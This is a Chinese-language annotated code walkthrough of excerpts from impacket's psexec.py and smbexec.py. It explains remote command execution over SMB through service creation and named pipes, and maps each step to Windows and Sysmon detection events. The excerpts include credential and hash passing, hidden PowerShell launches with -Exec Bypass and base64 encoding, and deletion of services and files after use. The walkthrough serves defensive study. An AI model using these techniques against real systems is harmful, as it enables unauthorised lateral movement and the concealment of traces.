# 拆解注释：`psexec.py` 与 `smbexec.py` 的服务执行链

- 原文件 A：库内 `../../../开源红队工具手册/impacket/examples/psexec.py`，行范围 45–223（核心结构体、`openPipe`、`doStuff`），另有 89–100（`run`）
- 原文件 B：库内 `../../../开源红队工具手册/impacket/examples/smbexec.py`，行范围 57–59、173–186、264–302
- 上游与许可：fortra/impacket，commit `0b1d15555abfcc71c9990b84e7a50d5008488107`，**Apache 2.0 改写版**（许可原文见库内 `../../../开源红队工具手册/impacket/LICENSE`）；两份文件与上游克隆副本逐文件 SHA-256 一致，本库不重复复制。
- 说明：仅逐行静态阅读，**未在任何环境运行**；下方注释只解释每行的协议语义与它在检测上的对应观测。

## 1. psexec：RemCom 线协议的结构体（45–63 行）

```python
# psexec.py 45–53
class RemComMessage(Structure):
    structure = (
        ('Command','4096s=""'),        # 47：要执行的完整命令行，定长 4096，空格填充
        ('WorkingDir','260s=""'),      # 48：目标侧工作目录，260 对应 MAX_PATH 的宽字符
        ('Priority','<L=0x20'),        # 49：CreateProcess 的优先级类，0x20 = NORMAL_PRIORITY_CLASS
        ('ProcessID','<L=0x01'),       # 50：客户端进程号（用于拼管道名，见 185 行）
        ('Machine','260s=""'),         # 51：随机 4 字符标记（170 行），避免多个客户端撞管道名
        ('NoWait','<L=0'),             # 52：是否不等待进程结束
    )
```

```python
# psexec.py 55–63
class RemComResponse(Structure):
    structure = (
        ('ErrorCode','<L=0'),          # 57：服务端启动进程的错误码
        ('ReturnCode','<L=0'),         # 58：子进程退出码
    )

RemComSTDOUT = "RemCom_stdout"      # 61：stdout 管道名前缀（实际名 = 前缀 + Machine + ProcessID，见 189 行）
RemComSTDIN  = "RemCom_stdin"       # 62
RemComSTDERR = "RemCom_stderr"      # 63
```

要点：这三个前缀加上随机 Machine 与 ProcessID 组成的管道名会在目标上创建 3 个命名管道（`stdout_pipe`/`stderr_pipe` 在 188–195 行以 `FILE_READ_DATA` 打开），因此 Sysmon 17/18 或 `\pipe\` 相关审计能看到 `RemCom_stdout*` 等名字——这是 impacket 版 psexec 相对微软 `PsExec.exe` 的差异型指纹。

## 2. psexec：绑定 SCM（89–100 行）

```python
# psexec.py 89–100
def run(self, remoteName, remoteHost):
    stringbinding = r'ncacn_np:%s[\pipe\svcctl]' % remoteName   # 90：SMB 命名管道绑定的 RPC，目标管道 \pipe\svcctl
    rpctransport = transport.DCERPCTransportFactory(stringbinding)  # 92
    rpctransport.set_dport(self.__port)                          # 93：通常 445
    rpctransport.setRemoteHost(remoteHost)                       # 94
    if hasattr(rpctransport, 'set_credentials'):
        rpctransport.set_credentials(self.__username, self.__password, self.__domain, self.__lmhash,
                                     self.__nthash, self.__aesKey)   # 97–98：明文/哈希/AES key 三种凭据材料都从这里进
    rpctransport.set_kerberos(self.__doKerberos, self.__kdcHost)   # 99：Kerberos 模式（OptH/PtT 的入口）
    self.doStuff(rpctransport)                                   # 100
```

## 3. psexec：`openPipe` 的等待与创建选项（102–119 行）

```python
# psexec.py 102–119
def openPipe(self, s, tid, pipe, accessMask):
    pipeReady = False
    tries = 50                                       # 104：最多 50 次
    while pipeReady is False and tries > 0:
        try:
            s.waitNamedPipe(tid, pipe)               # 107：对 \pipe\RemCom_communication 做等待（阻塞读语义）
            pipeReady = True
        except:
            tries -= 1                               # 110
            time.sleep(2)                            # 111：共最多约 100 秒，说明服务启动 + 管道就绪有延迟
    if tries == 0:
        raise Exception('Pipe not ready, aborting')  # 115：50 次都等不到 → 服务没起来/被杀
    fid = s.openFile(tid, pipe, accessMask, creationOption = 0x40, fileAttributes = 0x80)  # 117：FILE_OPEN 类 + NORMAL 属性
    return fid
```

## 4. psexec：`doStuff`（121–223 行，节选）

```python
# psexec.py 142–165
if self.__exeFile is None:
    installService = serviceinstall.ServiceInstall(rpctransport.get_smb_connection(),
        remcomsvc.RemComSvc(), self.__serviceName, self.__remoteBinaryName)   # 143：把内置 RemComSvc 写入 ADMIN$ 并准备服务
else:
    ...                                                                       # 146–150：或复制用户指定 exe
if installService.install() is False:                                         # 152：CreateService + 启动，失败则返回
    return
if self.__copyFile is not None:                                               # 159：可选额外文件复制（-c）
    installService.copy_file(self.__copyFile, installService.getShare(), os.path.basename(self.__copyFile))
    self.__command = os.path.basename(self.__copyFile) + ' ' + self.__command  # 162
tid = s.connectTree('IPC$')                                                   # 164：进入 IPC$
fid_main = self.openPipe(s, tid, r'\RemCom_communicaton', 0x12019f)           # 165：主控管道，accessMask 含读写
```

```python
# psexec.py 167–198
packet = RemComMessage()                                                      # 167
packet['Machine'] = ''.join([random.choice(string.ascii_letters) for _ in range(4)])  # 170
packet['Command'] = self.__command                                            # 173
packet['ProcessID'] = pid                                                     # 174
s.writeNamedPipe(tid, fid_main, packet.getData())                             # 176：把 4688 字节的请求写进管道
...
stdin_pipe = RemoteStdInPipe(...)   # 184–187：stdin 线程（FILE_WRITE_DATA|FILE_APPEND_DATA）
stdout_pipe = RemoteStdOutPipe(...) # 188–191：stdout 线程（FILE_READ_DATA）
stderr_pipe = RemoteStdErrPipe(...) # 192–195：stderr 线程（FILE_READ_DATA）
ans = s.readNamedPipe(tid, fid_main, 8)                                       # 198：读 8 字节 RemComResponse
```

```python
# psexec.py 200–209
if len(ans):
    retCode = RemComResponse(ans)                                             # 201
installService.uninstall()                                                    # 204：删除服务
if self.__copyFile is not None:
    s.deleteFile(installService.getShare(), os.path.basename(self.__copyFile))  # 207：删除被复制文件
sys.exit(retCode['ErrorCode'])                                                # 209
```

检测映射：`installService.install()` 隐含系统日志 7045 与服务启动 7036；`copy_file` 对应 `ADMIN$` 写入（5145 / Sysmon 11）；`openPipe` 成功后目标上存在 `\pipe\RemCom_communication`（Sysmon 17/18）；`RemComMessage` 写入之后才有 `cmd.exe` 子进程（4688 / Sysmon 1，父进程 `services.exe`）。

## 5. smbexec：常量与 `RemoteShell` 初始化（57–59、173–186 行）

```python
# smbexec.py 57–59
OUTPUT_FILENAME = '__output_' + ''.join([random.choice(string.ascii_letters) for _ in range(8)])  # 57
SMBSERVER_DIR = '__tmp'      # 58：SERVER 模式在本地的落盘目录
DUMMY_SHARE = 'TMP'          # 59：SHARE 模式在目标侧引用的共享名（实际指向攻击者起的 SMB server）
```

```python
# smbexec.py 173–186
class RemoteShell(cmd.Cmd):
    def __init__(self, share, rpc, mode, serviceName, shell_type):
        ...
        self.__output = '\\\\%COMPUTERNAME%\\' + self.__share + '\\' + OUTPUT_FILENAME  # 178：用环境变量在目标端展开主机名
        self.__shell = '%COMSPEC% /Q /c '                                              # 181：/Q 关闭命令回显
        self.__shell_type = shell_type                                                  # 182
        self.__pwsh = 'powershell.exe -NoP -NoL -sta -NonI -W Hidden -Exec Bypass -Enc '  # 183：无配置文件、隐藏窗口、Bypass、base64
```

## 6. smbexec：`execute_remote` 拼命令（277–302 行）

```python
# smbexec.py 277–302
def execute_remote(self, data, shell_type='cmd'):
    if shell_type == 'powershell':
        data = '$ProgressPreference="SilentlyContinue";' + data
        data = self.__pwsh + b64encode(data.encode('utf-16le')).decode()   # 280：UTF-16LE → base64
    batchFile = '%SYSTEMROOT%\\' + ''.join([random.choice(string.ascii_letters) for _ in range(8)]) + '.bat'  # 282
    command = self.__shell + 'echo ' + data + ' ^> ' + self.__output + ' 2^>^&1 > ' + batchFile + ' & ' + \
              self.__shell + batchFile                                  # 284–285：echo 写 bat，再执行 bat，两段输出重定向
    if self.__mode == 'SERVER':
        command += ' & ' + self.__copyBack                             # 287–288：复制回攻击者（copyBack 定义在 201 行附近）
    command += ' & ' + 'del ' + batchFile                              # 289：删 bat
    resp = scmr.hRCreateServiceW(self.__scmr, self.__scHandle, self.__serviceName, self.__serviceName,
                                 lpBinaryPathName=command, dwStartType=scmr.SERVICE_DEMAND_START)  # 292–293
    service = resp['lpServiceHandle']                                  # 294
    try:
        scmr.hRStartServiceW(self.__scmr, service)                     # 297：启动服务 → services.exe 解释命令行
    except:
        pass                                                           # 299：启动异常被吞掉（命令可能已执行但输出丢失）
    scmr.hRDeleteService(self.__scmr, service)                         # 300：删服务
    scmr.hRCloseServiceHandle(self.__scmr, service)                    # 301
    self.get_output()                                                   # 302
```

`lpBinaryPathName=command` 这一行是整套手法的根：服务镜像路径不是文件而是命令行，`services.exe` 以 `cmd /c` 风格解释它，从而一条命令对应一次服务生命周期（7045→7036→7040/删除）。

## 7. smbexec：`get_output`（264–275 行）

```python
# smbexec.py 264–275
...
    if self.__mode == 'SHARE':                                         # （上文分支）
        self.transferClient.getFile(self.__share, OUTPUT_FILENAME, output_callback)
        self.transferClient.deleteFile(self.__share, OUTPUT_FILENAME)  # 270：读后删
    else:
        fd = open(SMBSERVER_DIR + '/' + OUTPUT_FILENAME, 'rb')         # 272：SERVER 模式直接读本地
        output_callback(fd.read()); fd.close(); os.unlink(SMBSERVER_DIR + '/' + OUTPUT_FILENAME)  # 273–275
```

对照：psexec 的输出走管道；smbexec 的输出走 SMB 共享文件，所以目标上必然出现一次对 `__output_*` 文件的读、写（5145 / Sysmon 11）与删除（Sysmon 23/26）。
